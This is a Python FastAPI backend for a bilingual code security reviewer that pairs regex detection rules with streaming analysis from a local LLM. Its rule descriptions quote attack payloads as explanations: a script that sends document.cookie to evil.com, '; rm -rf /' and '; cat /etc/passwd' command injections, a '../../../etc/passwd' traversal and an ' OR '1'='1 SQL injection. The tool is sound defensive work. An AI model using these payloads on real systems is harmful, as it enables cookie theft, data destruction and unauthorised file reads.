from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import StreamingResponse
from pydantic import BaseModel
from typing import Literal
import httpx
import json
import re

app = FastAPI(title="Code Security Reviewer")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["http://localhost:3000"],
    allow_methods=["*"],
    allow_headers=["*"],
)

OLLAMA_URL = "http://ollama:11434"
MODEL = "codellama:7b"

STATIC_RULES = [
    {
        "id": "static_sqli",
        "title": {
            "es": "Posible inyección SQL",
            "en": "Possible SQL injection",
        },
        "type": "SQLi",
        "severity": "CRÍTICO",
        "pattern": r"(execute|query|executeQuery)\s*\([^)]*\+[^)]*\)|['\"]SELECT.+WHERE.+['\"].*\+",
        "description": {
            "es": "Se detecta concatenación de strings en una query SQL, patrón clásico de SQLi.",
            "en": "Strings are concatenated into a SQL query, the classic SQLi pattern.",
        },
        "exploit": {
            "es": "Un atacante puede inyectar ' OR '1'='1 para bypassear la autenticación o extraer datos.",
            "en": "An attacker can inject ' OR '1'='1 to bypass authentication or extract data.",
        },
        "fix": {
            "es": "Usa consultas parametrizadas: cursor.execute('SELECT * FROM users WHERE name = ?', (username,))",
            "en": "Use parameterized queries: cursor.execute('SELECT * FROM users WHERE name = ?', (username,))",
        }
    },
    {
        "id": "static_secret",
        "title": {
            "es": "Credencial o token hardcodeado",
            "en": "Hardcoded credential or token",
        },
        "type": "Secrets",
        "severity": "ALTO",
        "pattern": r"(password|passwd|secret|token|api_key|apikey|DB_PASS)\s*=\s*['\"][^'\"]{4,}['\"]",
        "description": {
            "es": "Se detecta una credencial o token hardcodeado directamente en el código fuente.",
            "en": "A credential or token is hardcoded in the source code.",
        },
        "exploit": {
            "es": "Cualquiera con acceso al repositorio o al binario puede extraer la credencial.",
            "en": "Anyone with access to the repository or the binary can extract the credential.",
        },
        "fix": {
            "es": "Usa variables de entorno: os.environ.get('SECRET_TOKEN')",
            "en": "Use environment variables: os.environ.get('SECRET_TOKEN')",
        }
    },
    {
        "id": "static_debug",
        "title": {
            "es": "Modo debug activo en producción",
            "en": "Debug mode enabled in production",
        },
        "type": "Otro",
        "severity": "MEDIO",
        "pattern": r"debug\s*=\s*True",
        "description": {
            "es": "El modo debug expone stack traces, variables internas y puede habilitar una consola interactiva.",
            "en": "Debug mode exposes stack traces and internal variables, and can enable an interactive console.",
        },
        "exploit": {
            "es": "Un atacante puede ver errores detallados del sistema y en Flask ejecutar código arbitrario via Werkzeug debugger.",
            "en": "An attacker can see detailed system errors and, in Flask, run arbitrary code through the Werkzeug debugger.",
        },
        "fix": {
            "es": "Elimina debug=True o usa: app.run(debug=os.environ.get('DEBUG', False))",
            "en": "Remove debug=True or use: app.run(debug=os.environ.get('DEBUG', False))",
        }
    },
    {
        "id": "static_path",
        "title": {
            "es": "Path traversal potencial",
            "en": "Potential path traversal",
        },
        "type": "PathTraversal",
        "severity": "ALTO",
        "pattern": r"(open|path\.join|readFile|sendFile)\s*\([^)]*request\.(args|params|body|query|getParameter)",
        "description": {
            "es": "Se usa input del usuario directamente para construir rutas de ficheros.",
            "en": "User input is used directly to build file paths.",
        },
        "exploit": {
            "es": "Un atacante puede usar '../../../etc/passwd' para leer ficheros arbitrarios del sistema.",
            "en": "An attacker can use '../../../etc/passwd' to read arbitrary files on the system.",
        },
        "fix": {
            "es": "Valida y sanitiza la ruta: usa os.path.basename(filename) y una whitelist de extensiones permitidas.",
            "en": "Validate and sanitize the path: use os.path.basename(filename) and an allowlist of extensions.",
        }
    },
    {
        "id": "static_xss",
        "title": {
            "es": "XSS reflejado potencial",
            "en": "Potential reflected XSS",
        },
        "type": "XSS",
        "severity": "ALTO",
        "pattern": r"(println|print|write|render_template_string|innerHTML)\s*\([^)]*\+[^)]*\)",
        "description": {
            "es": "Se detecta input del usuario concatenado directamente en la respuesta HTML.",
            "en": "User input is concatenated directly into the HTML response.",
        },
        "exploit": {
            "es": "Un atacante puede inyectar <script>document.location='https://evil.com?c='+document.cookie</script>",
            "en": "An attacker can inject <script>document.location='https://evil.com?c='+document.cookie</script>",
        },
        "fix": {
            "es": "Escapa el output: usa html.escape(username) en Python o textContent en lugar de innerHTML en JS.",
            "en": "Escape the output: use html.escape(username) in Python, or textContent instead of innerHTML in JS.",
        }
    },
    {
        "id": "static_cmdi",
        "title": {
            "es": "Command injection potencial",
            "en": "Potential command injection",
        },
        "type": "Otro",
        "severity": "CRÍTICO",
        "pattern": r"(exec|system|popen|spawn|Runtime\.getRuntime\(\)\.exec)\s*\([^)]*\+",
        "description": {
            "es": "Se ejecutan comandos del sistema con input del usuario sin sanitizar.",
            "en": "System commands are run with unsanitized user input.",
        },
        "exploit": {
            "es": "Un atacante puede inyectar ; rm -rf / o ; cat /etc/passwd para ejecutar comandos arbitrarios.",
            "en": "An attacker can inject ; rm -rf / or ; cat /etc/passwd to run arbitrary commands.",
        },
        "fix": {
            "es": "Nunca uses input del usuario en comandos del sistema. Usa subprocess.run(['ping', ip], shell=False)",
            "en": "Never use user input in system commands. Use subprocess.run(['ping', ip], shell=False)",
        }
    },
]

def static_analysis(code: str, lang: str = "es") -> list:
    findings = []
    for i, rule in enumerate(STATIC_RULES):
        if re.search(rule["pattern"], code, re.IGNORECASE):
            findings.append({
                "id": i + 1,
                "title": rule["title"][lang],
                "type": rule["type"],
                "severity": rule["severity"],
                "line": None,
                "description": rule["description"][lang],
                "exploit": rule["exploit"][lang],
                "fix": rule["fix"][lang],
                "source": "static"
            })
    return findings

SYSTEM_PROMPT = {
    "es": """Eres un experto en ciberseguridad. Analiza el código y busca vulnerabilidades NO detectadas aún.
Devuelve ÚNICAMENTE JSON válido con este formato exacto, sin texto adicional:
{
  "summary": "resumen breve",
  "risk_level": "CRÍTICO|ALTO|MEDIO|BAJO|SEGURO",
  "findings": [
    {
      "id": 99,
      "title": "nombre vulnerabilidad",
      "type": "SQLi|XSS|IDOR|Secrets|CSRF|Auth|PathTraversal|CVE|Otro",
      "severity": "CRÍTICO|ALTO|MEDIO|BAJO",
      "line": null,
      "description": "qué está mal",
      "exploit": "cómo se explotaría",
      "fix": "código o explicación del fix"
    }
  ]
}
Si no encuentras vulnerabilidades adicionales devuelve findings como array vacío.""",
    "en": """You are a cybersecurity expert. Analyze the code and look for vulnerabilities NOT detected yet.
Return ONLY valid JSON in this exact format, with no extra text. Write every text in English:
{
  "summary": "brief summary",
  "risk_level": "CRITICAL|HIGH|MEDIUM|LOW|SAFE",
  "findings": [
    {
      "id": 99,
      "title": "vulnerability name",
      "type": "SQLi|XSS|IDOR|Secrets|CSRF|Auth|PathTraversal|CVE|Other",
      "severity": "CRITICAL|HIGH|MEDIUM|LOW",
      "line": null,
      "description": "what is wrong",
      "exploit": "how it would be exploited",
      "fix": "code or explanation of the fix"
    }
  ]
}
If you find no additional vulnerabilities, return findings as an empty array.""",
}

# La API usa siempre los mismos códigos, sea cual sea el idioma: la interfaz les pone nombre.
CODES = {"CRITICAL": "CRÍTICO", "HIGH": "ALTO", "MEDIUM": "MEDIO", "LOW": "BAJO", "SAFE": "SEGURO"}

def canonical(value) -> str:
    code = str(value or "").strip().upper()
    return CODES.get(code, code)

class CodeRequest(BaseModel):
    code: str
    language: str
    lang: Literal["es", "en"] = "es"  # idioma de las respuestas

@app.get("/health")
async def health():
    return {"status": "ok"}

@app.on_event("startup")
async def warmup():
    try:
        async with httpx.AsyncClient(timeout=30.0) as client:
            await client.post(
                f"{OLLAMA_URL}/api/generate",
                json={"model": MODEL, "prompt": "hi", "stream": False}
            )
    except:
        pass

@app.post("/analyze")
async def analyze(request: CodeRequest):
    static_findings = static_analysis(request.code, request.lang)

    async def stream():
        # 1. Hallazgos estáticos inmediatos
        yield json.dumps({"type": "static", "findings": static_findings}) + "\n"

        # 2. Stream de tokens de la IA
        found = [f["title"] for f in static_findings]
        intro = {
            "es": f"Lenguaje: {request.language}\n\nYa detectadas: {found}\n\nBusca vulnerabilidades ADICIONALES en:",
            "en": f"Language: {request.language}\n\nAlready detected: {found}\n\nLook for ADDITIONAL vulnerabilities in:",
        }[request.lang]
        prompt = f"{intro}\n```{request.language}\n{request.code}\n```"

        full_response = ""
        try:
            async with httpx.AsyncClient(timeout=300.0) as client:
                async with client.stream(
                    "POST",
                    f"{OLLAMA_URL}/api/generate",
                    json={
                        "model": MODEL,
                        "system": SYSTEM_PROMPT[request.lang],
                        "prompt": prompt,
                        "stream": True,
                        "format": "json"
                    }
                ) as response:
                    async for line in response.aiter_lines():
                        if not line.strip():
                            continue
                        try:
                            chunk = json.loads(line)
                            token = chunk.get("response", "")
                            full_response += token

                            # Emitir token por token al frontend
                            yield json.dumps({"type": "token", "token": token}) + "\n"

                            if chunk.get("done"):
                                # Parsear JSON final
                                try:
                                    ai_data = json.loads(full_response)
                                    ai_data["risk_level"] = canonical(ai_data.get("risk_level"))
                                    offset = len(static_findings)
                                    for i, f in enumerate(ai_data.get("findings", [])):
                                        f["id"] = offset + i + 1
                                        f["source"] = "ai"
                                        f["severity"] = canonical(f.get("severity"))
                                    yield json.dumps({"type": "ai", "data": ai_data}) + "\n"
                                except:
                                    yield json.dumps({"type": "ai", "data": {"summary": {"es": "Análisis completado", "en": "Analysis complete"}[request.lang], "risk_level": "MEDIO", "findings": []}}) + "\n"
                        except:
                            continue

        except Exception as e:
            yield json.dumps({"type": "error", "message": str(e)}) + "\n"

    return StreamingResponse(stream(), media_type="application/x-ndjson")
